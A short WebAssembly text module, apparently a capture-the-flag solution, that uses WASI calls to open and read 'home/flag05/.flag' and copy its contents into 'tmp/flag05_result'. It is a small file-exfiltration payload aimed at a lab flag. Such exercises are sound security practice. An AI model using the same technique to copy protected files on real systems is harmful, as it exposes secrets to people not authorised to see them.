(module
    (import "wasi_snapshot_preview1" "path_open"
        (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)
        )
    )

    (import "wasi_snapshot_preview1" "fd_read"
        (func $read (param i32 i32 i32 i32) (result i32)
        )
    )

    (import "wasi_snapshot_preview1" "fd_write"
        (func $write (param i32 i32 i32 i32) (result i32)
        )
    )

    (memory (export "memory") 1)
    (data (i32.const 100) "home/flag05/.flag")
    (data (i32.const 300) "tmp/flag05_result")

    (func (export "_start")
        (if (call $open
                (i32.const 3) (i32.const 0) (i32.const 100) (i32.const 17) (i32.const 0)
                (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 120)
            )
            (then (return))
        )

        (i32.store (i32.const 128) (i32.const 200))
        (i32.store (i32.const 132) (i32.const 100))

        (drop (call $read
                (i32.load (i32.const 120))
                (i32.const 128) (i32.const 1) (i32.const 140)
              )
        )

        (i32.store (i32.const 144) (i32.const 200))
        (i32.store (i32.const 148) (i32.load (i32.const 140)))

        (drop (call $open
                (i32.const 3) (i32.const 0)
                (i32.const 300) (i32.const 17)
                (i32.const 9) (i64.const 64) (i64.const 0)
                (i32.const 0) (i32.const 160)
              )
        )

        (drop (call $write
                (i32.load (i32.const 160))
                (i32.const 144) (i32.const 1) (i32.const 152)
              )
        )
    )
)